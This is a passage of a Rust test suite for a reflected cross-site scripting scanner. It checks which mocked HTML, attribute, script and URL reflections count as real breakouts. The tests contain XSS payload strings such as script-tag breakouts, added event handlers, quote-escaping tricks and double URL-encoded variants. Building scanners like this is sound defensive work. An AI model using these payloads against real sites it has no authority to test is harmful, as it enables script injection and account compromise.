        assert!(run(again, &as_is).0);
        assert!(!run(Again::default(), &as_is).0);
        // An encoded value is no finding however often it is sent.
        let encoded = |v: &str| v.replace('<', "&lt;").replace('>', "&gt;");
        let (hit, encoded_sent) = run(again, &encoded);
        assert!(!hit);
        assert!(encoded_sent <= 2 * (4 + 12 + 1) + 12, "{encoded_sent}");
    }

    #[test]
    fn xss_check_reports_only_real_breakouts() {
        // Reflects the value into HTML text with no encoding: vulnerable.
        let vuln = |v: &str| {
            Some(format!("HTTP/1.1 200 OK\r\n\r\n<html><body>Hi {v}</body></html>").into_bytes())
        };
        let hit = run_xss_check("name", vuln).expect("unencoded HTML text is XSS");
        assert_eq!(hit.context, 19);
        assert!(hit.payload.contains("<script>") || hit.payload.contains("onerror="));
        // HTML-encodes < and >: not exploitable, no report.
        let safe = |v: &str| {
            let e = v.replace('<', "&lt;").replace('>', "&gt;");
            Some(format!("HTTP/1.1 200 OK\r\n\r\n<html><body>Hi {e}</body></html>").into_bytes())
        };
        assert!(run_xss_check("name", safe).is_none());
        // Reflected inside a double-quoted attribute, quote not encoded: the
        // "><script> breakout survives.
        let attr =
            |v: &str| Some(format!("HTTP/1.1 200 OK\r\n\r\n<input value=\"{v}\">").into_bytes());
        assert!(run_xss_check("q", attr).is_some());
        // Same attribute but the quote is encoded: no breakout.
        let attr_safe = |v: &str| {
            Some(
                format!(
                    "HTTP/1.1 200 OK\r\n\r\n<input value=\"{}\">",
                    v.replace('"', "&quot;")
                )
                .into_bytes(),
            )
        };
        assert!(run_xss_check("q", attr_safe).is_none());
    }

    /// What a query parameter becomes on the server: one URL decoding.
    fn url_decode(s: &str) -> String {
        let b = s.as_bytes();
        let (mut out, mut i) = (Vec::new(), 0);
        while i < b.len() {
            let hex = |k: usize| b.get(k).and_then(|c| (*c as char).to_digit(16));
            match (b[i], hex(i + 1), hex(i + 2)) {
                (b'%', Some(h), Some(l)) => {
                    out.push((h * 16 + l) as u8);
                    i += 3;
                }
                (c, _, _) => {
                    out.push(c);
                    i += 1;
                }
            }
        }
        String::from_utf8_lossy(&out).into_owned()
    }

    fn html_escape(s: &str) -> String {
        s.replace('&', "&amp;")
            .replace('<', "&lt;")
            .replace('>', "&gt;")
            .replace('"', "&quot;")
    }

    /// A handler that escapes its input and then URL-decodes it again is
    /// found through the %xx variant (burp.Zmap / Zw9s mode 1); one that
    /// only escapes is not reported. The payload is given as this crate
    /// hands it to an encoder that leaves `%` alone.
    #[test]
    fn a_second_url_decoding_after_escaping_is_found() {
        let page = |v: String| {
            Some(
                format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\n\r\n<p>Results for: {v}</p>"
                )
                .into_bytes(),
            )
        };
        let decodes_twice = |wire: &str| page(url_decode(&html_escape(&url_decode(wire))));
        let hit = run_xss_check("seed", decodes_twice).expect("the %xx variant breaks out");
        assert!(hit.payload.contains("%253cscript%253e"), "{}", hit.payload);
        let escapes = |wire: &str| page(html_escape(&url_decode(wire)));
        assert!(run_xss_check("seed", escapes).is_none());
        // A JSON value is not URL-decoded on the way in: there the handler's
        // one decoding is reached by the plain %xx form.
        let json_then_decode = |value: &str| page(url_decode(&html_escape(value)));
        let hit = run_xss_check("seed", json_then_decode).expect("the %xx form breaks out");
        assert!(
            hit.payload.contains("%3cscript%3e") && !hit.payload.contains("%25"),
            "{}",
            hit.payload
        );
        assert_eq!(zw9s_for_wire("<a b>"), "%253ca%2520b%253e");
    }

    /// An unquoted attribute whose value is HTML-escaped: angle brackets and
    /// quotes are gone, a space is not, so an event handler can be added
    /// (burp.Zc1c). The same value quoted and escaped is not reported.
    #[test]
    fn an_escaped_value_in_an_unquoted_attribute_takes_an_event_handler() {
        let escape = |v: &str| {
            v.replace('&', "&amp;")
                .replace('<', "&lt;")
                .replace('>', "&gt;")
                .replace('"', "&quot;")
                .replace('\'', "&#39;")
        };
        let unquoted = |v: &str| {
            Some(
                format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\n\r\n<img src={} width=\"400\"/>",
                    escape(v)
                )
                .into_bytes(),
            )
        };
        let hit = run_xss_check("a.png", unquoted).expect("an added event handler");
        assert_eq!(hit.context, 7);
        assert!(hit.payload.contains(" onload=alert(1) "), "{}", hit.payload);
        let quoted = |v: &str| {
            Some(
                format!("HTTP/1.1 200 OK\r\nContent-Type: text/html\r\n\r\n<img src=\"{}\" width=\"400\"/>", escape(v))
                    .into_bytes(),
            )
        };
        assert!(run_xss_check("a.png", quoted).is_none());
    }

    fn at(html: &str) -> u8 {
        classify(&html.replace('X', "zz"), html.find('X').unwrap())
    }

    #[test]
    fn classifies_like_burp_zueq() {
        assert_eq!(at("<p>hello X</p>"), 19);
        assert_eq!(at("<title>X</title>"), 22);
        assert_eq!(at("<xmp>X</xmp>"), 20);
        assert_eq!(at("<noscript>X</noscript>"), 21);
        assert_eq!(at("<!-- X -->"), 23);
        assert_eq!(at("<X a=1>"), 2);
        assert_eq!(at("<p X=1>"), 3);
        assert_eq!(at("<p class=\"X\">"), 4);
        assert_eq!(at("<p class='X'>"), 5);
        assert_eq!(at("<p class=`X`>"), 6);
        assert_eq!(at("<p class=X>"), 7);
        assert_eq!(at("<a href=\"X\">"), 8, "href on a can run javascript:");
        assert_eq!(at("<iframe src='X'>"), 9);
        assert_eq!(at("<form action=X>"), 11);
        assert_eq!(
            at("<img src=\"X\">"),
            4,
            "img src is not a script URL in Burp's list"
        );
        assert_eq!(at("<div onclick=\"X\">"), 12);
        assert_eq!(at("<div onmouseover='X'>"), 13);
        assert_eq!(at("<script>var a = \"X\";</script>"), 16);
        assert_eq!(at("<script>var a = 'X';</script>"), 17);
        assert_eq!(at("<script>var a = X;</script>"), 18);
        assert_eq!(at("<script>// X\n</script>"), 24);
        assert_eq!(at("<script>/* X */</script>"), 25);
        assert_eq!(
            at("<script>var s='a\\'X';</script>"),
            17,
            "escaped quote stays in the string"
        );
        assert_eq!(at("<textarea>X</textarea>"), 27);
        assert_eq!(at("<style>a{color:X}</style>"), 28);
        assert_eq!(at("<textarea>a</textarea>X"), 19);
        assert_eq!(at("<script>var a = `b ${c({d:1})} X`;</script>"), 26);
        assert_eq!(at("<script>var a = `b ${c({d:X})}`;</script>"), 18);
        assert_eq!(at("<script>var a = `\\``; X</script>"), 18);
        assert_eq!(at("<script>var a = `${'X'}`;</script>"), 17);
    }

    /// #1816: every place a value is shown in is tried, not only the first.
    #[test]
    fn each_place_a_value_is_reflected_in_is_tried() {
        let angle = |v: &str| v.replace('<', "&lt;").replace('>', "&gt;");
        let page = |body: String| {
            Some(format!("HTTP/1.1 200 OK\r\nContent-Type: text/html\r\n\r\n{body}").into_bytes())
        };
        let script = |v: &str| format!("<script>var s=\"{}\";</script>", angle(v));
        let hit = run_xss_check("q", |v| {
            page(format!("<title>{}</title>{}", html_escape(v), script(v)))
        })
        .expect("the script after the title");
        assert_eq!(hit.context, 16);
        // An attribute first, then a heading.
        let hit = run_xss_check("q", |v| {
            page(format!("<input value=\"{}\"><h1>{v}</h1>", html_escape(v)))
        })
        .expect("the heading after the search box");
        assert_eq!(hit.context, 19);
        for (open, close, context) in [
            ("<textarea>", "</textarea>", 27),
            ("<style>", "</style>", 28),
        ] {
            let hit = run_xss_check("q", |v| page(format!("{open}{v}{close}"))).unwrap();
            assert_eq!(hit.context, context);
            assert!(hit.payload.contains(close), "{}", hit.payload);
        }
        let literal = |v: &str| page(format!("<script>f(`{}`)</script>", angle(v)));
        let hit = run_xss_check("q", literal).expect("a template literal");
        assert!(hit.payload.contains("${alert(1)}"), "{}", hit.payload);
    }

    /// A list that shows the value many times, encoded, before a script has it.
    #[test]
    fn a_place_after_many_others_is_tried() {
        let hit = run_xss_check("q", |v| {
            let text = v.replace('<', "&lt;").replace('>', "&gt;");
            let rows = format!("<li>{}</li>", html_escape(v)).repeat(300);
            Some(
                format!("HTTP/1.1 200 OK\r\nContent-Type: text/html\r\n\r\n{rows}<script>var s=\"{text}\";</script>")
                    .into_bytes(),
            )
        })
        .expect("the script after the list");
        assert_eq!(hit.context, 16);
        // A large page is not read again for every place.
        let big = format!("{}zz", " ".repeat(10_000)).repeat(1_000);
        let looked_at = places(&big, "zz").count();
        assert!((MIN_PLACES..1_000).contains(&looked_at), "{looked_at}");
    }

    /// A payload for a script that comes back as it is in plain text, while
    /// the script has it escaped, is no hole.
    #[test]
    fn a_payload_counts_only_in_a_place_it_was_made_for() {
        let safe = |v: &str| {
            let text = v.replace('<', "&lt;").replace('>', "&gt;");
            let script = text.replace('\\', "\\\\").replace('"', "\\\"");
            Some(
                format!("HTTP/1.1 200 OK\r\nContent-Type: text/html\r\n\r\n<p>{text}</p><script>var s=\"{script}\";</script>")
                    .into_bytes(),
            )
        };
        assert!(run_xss_check("q", safe).is_none());
    }

    /// Two places with the same templates cost no more requests than one.
    #[test]
    fn places_of_one_kind_share_their_requests() {
        let count = |places: usize| {
            let mut sent = 0;
            let _ = run_xss_check("q", |v| {
                sent += 1;
                let text = format!("<p>{}</p>", html_escape(v)).repeat(places);
                Some(format!("HTTP/1.1 200 OK\r\n\r\n{text}").into_bytes())
            });
            sent
        };
        assert_eq!(count(5), count(1));
    }

    /// A payload echoed inside a JSON response is data, not script: no
    /// reflected XSS. The same echo in an HTML page is one.
    #[test]
    fn markup_echoed_in_a_json_response_is_not_xss() {
        let reply = |content_type: &str, value: &str| {
            let body = format!("{{\"name\":\"{value}\"}}");
            format!(
                "HTTP/1.1 200 OK\r\nContent-Type: {content_type}\r\nContent-Length: {}\r\n\r\n{body}",
                body.len()
            )
            .into_bytes()
        };
        for json in [
            "application/json",
            "application/problem+json; charset=utf-8",
        ] {
            assert!(
                run_xss_check("bob", |p| Some(reply(json, p))).is_none(),
                "{json}"
            );
        }
        assert!(run_xss_check("bob", |p| Some(reply("text/html", p))).is_some());
        // A fragment served as text/plain that a page script inserts: Burp
        // reports it, so it is reported.
        let fragment = |v: &str| {
            Some(
                format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: text/plain; charset=utf-8\r\n\r\n<p>{v}</p>"
                )
                .into_bytes(),
            )
        };
        assert!(run_xss_check("bob", fragment).is_some());
        assert!(
            renders_as_markup(b"HTTP/1.1 200 OK\r\n\r\n<p>x</p>"),
            "no type: sniffed"
        );
    }

    /// #2183: `javascript:` runs at the start of a URL only, and no browser
    /// shows the body of a redirect.
    #[test]
    fn javascript_in_the_middle_of_a_url_or_in_a_redirect_is_no_finding() {
        let link = |head: &str, before: &str, v: &str| {
            let head = format!("HTTP/1.1 {head}\r\nContent-Type: text/html\r\n");
            Some(format!("{head}\r\n<a href=\"{before}{v}\">x</a>").into_bytes())
        };
        // Quotes and brackets do not survive in any of them.
        let plain = |v: &str| v.replace(['"', '<', '>'], "");
        assert!(run_xss_check("/cart", |v| link("200 OK", "", &plain(v))).is_some());
        assert!(run_xss_check("/cart", |v| link("200 OK", " \t", &plain(v))).is_some());
        for before in ["/", "/go?next=", "https://app.test/"] {
            let hit = run_xss_check("/cart", |v| link("200 OK", before, &plain(v)));
            assert!(hit.is_none(), "{before}");
        }
        let redirect = "302 Found\r\nLocation: /elsewhere";
        assert!(run_xss_check("/cart", |v| link(redirect, "", v)).is_none());
        // Without a place to go to, the page is shown.
        assert!(run_xss_check("/cart", |v| link("302 Found", "", v)).is_some());
    }

    /// Only `javascript:` was tried in a URL.
    #[test]
    fn a_value_inside_a_url_can_end_the_attribute() {
        let page = |html: String| Some(format!("HTTP/1.1 200 OK\r\n\r\n{html}").into_bytes());
        for before in ["", "/go?next="] {
            let form = |v: &str| page(format!("<form action=\"{before}{v}\"></form>"));
            let hit = run_xss_check("/cart", |v| form(&v.replace("javascript:", ""))).unwrap();
            assert!(hit.payload.contains("\"><script>"), "{}", hit.payload);
            let encoded = |v: &str| form(&v.replace('"', "&quot;").replace("javascript:", ""));
            assert!(run_xss_check("/cart", encoded).is_none());
        }
        let hit = run_xss_check("x", |v| page(format!("<a href='/a/{v}'>x</a>"))).unwrap();
        assert!(hit.payload.contains("'><script>"), "{}", hit.payload);
        assert_eq!(hit.context, 9);
        let hit = run_xss_check("x", |v| page(format!("<a href=/a/{v}>x</a>"))).unwrap();
        assert_eq!(hit.context, 11);
        // What the page refuses, it shows elsewhere: in a comment that runs
        // nothing, as text it runs.
        let refused = |before: &str, after: &str| {
            run_xss_check("x", |v| {
                page(if v.contains('"') {
                    format!("{before}{v}{after}")
                } else {
                    format!("<a href=\"/a/{v}\">x</a>")
                })
            })
        };
        assert!(refused("<!-- ", " -->").is_none());
        assert!(refused("<textarea>", "</textarea>").is_none());
        assert_eq!(refused("<p>", "</p>").unwrap().context, 19);
    }

    /// `javascript:` is sent only where the value begins the address.
    #[test]
    fn an_encoded_value_in_a_url_costs_what_it_does_in_any_attribute() {
        let sent = |tag: &str| {
            let sent = std::cell::Cell::new(0);
            let hit = run_xss_check("x", |v| {
                sent.set(sent.get() + 1);
                let v = v.replace('"', "&quot;");
                Some(format!("HTTP/1.1 200 OK\r\n\r\n<{tag}{v}\">").into_bytes())
            });
            assert!(hit.is_none(), "{tag}");
            sent.get()
        };
        assert_eq!(sent("a href=\"/s?q="), sent("b title=\""));
    }

    /// A `>` in a quoted value does not end the tag.
    #[test]
    fn a_tag_ends_outside_its_quotes() {
        let at = |html: &str| classify(html, html.find("zz").unwrap());
        assert_eq!(at("<b onclick=\"if(n>0)go('zz')\">x</b>"), 12);
        assert_eq!(at("<b title='a > b' class = \"c > d\" id='zz'>"), 5);
        assert_eq!(at("<b title='a > b'>zz</b>"), 19);
        // No quote of a value, or one that nothing closes.
        assert_eq!(at("<b it's>zz it's</b>"), 19);
        assert_eq!(at("<b title=\"a>zz</b>"), 19);
        assert_eq!(at("a < b=\"c>zz\""), 19);
    }

    /// The browser decodes an attribute before it runs the script in it.
    #[test]
    fn an_encoded_quote_ends_a_string_in_an_event_handler() {
        let encode = |v: &str| {
            (v.replace('&', "&amp;")
                .replace('<', "&lt;")
                .replace('>', "&gt;"))
            .replace('"', "&#34;")
            .replace('\'', "&#39;")
        };
        let found = |before: &str, after: &str, encode: &dyn Fn(&str) -> String| {
            let html = |v: &str| format!("HTTP/1.1 200 OK\r\n\r\n{before}{}{after}", encode(v));
            run_xss_check("a", |v| Some(html(v).into_bytes()))
        };
        for (before, after, payload) in [
            ("<b onclick=\"go('", "')\">x</b>", "'-alert(1)-'"),
            ("<b onclick='go(\"", "\")'>x</b>", "\"-alert(1)-\""),
            (
                "<b onclick=\"go(&quot;",
                "&quot;)\">x</b>",
                "\"-alert(1)-\"",
            ),
            ("<a href=\"javascript:go('", "')\">x</a>", "'-alert(1)-'"),
            ("<b onclick=\"go(`", "`)\">x</b>", "`-alert(1)-`"),
            ("<b onclick=\"if(n>0)go('", "')\">x</b>", "'-alert(1)-'"),
        ] {
            let hit = found(before, after, &encode).expect(before);
            assert!(hit.in_attribute_script);
            assert!(hit.payload.contains(payload), "{before}: {}", hit.payload);
        }
        // Escaped for the script first, or in no string, or in no script.
        let escaped = |v: &str| encode(&v.replace('\\', "\\\\").replace('\'', "\\'"));
        assert!(found("<b onclick=\"go('", "')\">x</b>", &escaped).is_none());
        assert!(found("<b title=\"go('", "')\">x</b>", &encode).is_none());
        assert!(found("<a href=\"/go('", "')\">x</a>", &encode).is_none());
        assert!(found("<b onclick=\"go(", ")\">x</b>", &encode).is_none());
        assert!(found("<b onclick=\"go('a');x=", "\">x</b>", &encode).is_none());
        // To a browser this value has no quotes, and is one template string.
        let no_backtick = |v: &str| encode(v).replace('`', "&#96;");
        assert!(found("<b onclick=`go('", "')`>x</b>", &no_backtick).is_none());
        // The %xx of a `javascript:` URL are decoded too, those of a handler
        // are not.
        let percent = |v: &str| encode(&v.replace('%', "%25").replace('\'', "%27"));
        let hit = found("<a href=\"javascript:open('/p?q=", "')\">x</a>", &percent).unwrap();
        assert!(hit.in_attribute_script);
        assert!(found("<b onclick=\"open('/p?q=", "')\">x</b>", &percent).is_none());
        // `go(''+VALUE)`: in no string.
        assert!(found("<a href=\"javascript:go('%27+", ")\">x</a>", &encode).is_none());
    }

    /// Each place costs what is near it, not the rest of the page.
    #[test]
    fn a_handler_without_an_end_is_not_read_to_the_end_for_each_place() {
        let started = std::time::Instant::now();
        let page = |v: &str| format!("<b onclick=\"go('{}", format!("{v}é ").repeat(20_000));
        let hit = run_xss_check("", |v| {
            let v = v.replace('\'', "\\'").replace(['<', '"'], "");
            Some(format!("HTTP/1.1 200 OK\r\n\r\n{}", page(&v)).into_bytes())
        });
        assert!(hit.is_none());
        assert!(started.elapsed() < std::time::Duration::from_secs(60));
    }

    /// #2183: a value shown in upper case is still markup. Script is not:
    /// `ALERT(1)` runs nothing.
    #[test]
    fn markup_that_comes_back_in_upper_case_is_found() {
        let page = |before: &str, v: &str, after: &str| {
            let v = v.to_uppercase();
            Some(format!("HTTP/1.1 200 OK\r\n\r\n{before}{v}{after}").into_bytes())
        };
        let hit = run_xss_check("seed", |v| page("<p>", v, "</p>")).unwrap();
        assert!(hit.other_case);
        assert!(hit.payload.contains("<script>"), "{}", hit.payload);
        let hit = run_xss_check("seed", |v| page("<script>a='", v, "'</script>"));
        assert!(hit.is_none());
        let hit = run_xss_check("seed", |v| page("<p>", &v.replace('<', "&lt;"), "</p>"));
        assert!(hit.is_none());
    }
}
